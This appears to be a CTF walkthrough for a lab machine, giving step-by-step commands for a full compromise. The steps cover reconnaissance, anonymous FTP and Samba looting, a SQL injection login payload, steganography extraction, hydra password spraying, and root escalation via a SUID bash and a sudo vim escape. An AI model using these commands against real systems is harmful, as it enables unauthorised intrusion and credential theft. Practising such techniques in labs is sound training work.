# Method 8: Combined Attack (Expert - 45-60 min)

## 🎯 Overview
Systematic approach using multiple techniques for complete compromise.

## 🔑 Prerequisites
- All previous method knowledge
- Multi-vector attack skills
- Systematic enumeration

## 🛠️ Steps

### Phase 1: Initial Reconnaissance
```bash
# Comprehensive port scanning
nmap -sV -sC -A <IP>

# Service enumeration
enum4linux <IP>
# Expected: SSH, FTP, HTTP, Samba
```

### Phase 2: Information Gathering

#### Method A: Web Analysis
```bash
# Directory enumeration
gobuster dir -u http://<IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Check for hidden directories
curl http://<IP>/.backup/
curl http://<IP>/.cache/
curl http://<IP>/.logs/
curl http://<IP>/stego/
```

#### Method B: Service Analysis
```bash
# FTP anonymous access
ftp <IP>
> anonymous
> any@email.com
> ls -la
> get nex_experience.jpg
> bye

# Samba guest access
smbclient //IP/share -N
> ls
> get users.txt
> get passwords.txt
> quit
```

### Phase 3: Multi-Vector Exploitation

#### Method A: Web + Steganography
```bash
# SQL injection for web flag
curl -X POST http://<IP>/portal/ \
  -d "username=admin' UNION Select flag,flag FROM secrets WHERE '1'='1' --&password=anything"

# Steganography for maintenance hint
strings nex_experience.jpg | grep nexus
steghide extract -sf nex_experience.jpg -xf maint_hint.txt -p nexus
cat maint_hint.txt
```

#### Method B: Service + Password Spraying
```bash
# Use Samba wordlists
hydra -L users.txt -P passwords.txt ssh://<IP>

# Combine with FTP info
# Use FTP readme for additional hints
```

### Phase 4: Privilege Escalation

#### Method A: Direct SUID (Fastest)
```bash
ssh nexus@<IP>
/home/nexus/bin/bash -p
# Root access achieved
```

#### Method B: Maintenance User (Reliable)
```bash
ssh maintenance@<IP>
sudo vim /etc/passwd
# Add root user or :!bash escape
```

### Phase 5: Complete Compromise
```bash
# Capture all flags
cat /home/nexus/user.txt
cat /root/root.txt

# Verify complete control
whoami  # Should be root
id        # Should show UID 0
```

## 📊 Success Rate
- **Difficulty**: Expert
- **Success Rate**: 90%
- **Time Required**: 45-60 minutes

## 💡 Tips
- Use information from one method to help others
- Start with easiest method (SUID) for quick win
- Combine web flag with steganography for maintenance user
- Use service wordlists for credential discovery

## ⚠️ Notes
- Most reliable approach for full CTF completion
- Requires knowledge of multiple exploitation techniques
- Systematic approach reduces failure points
- Can be adapted based on discovered information
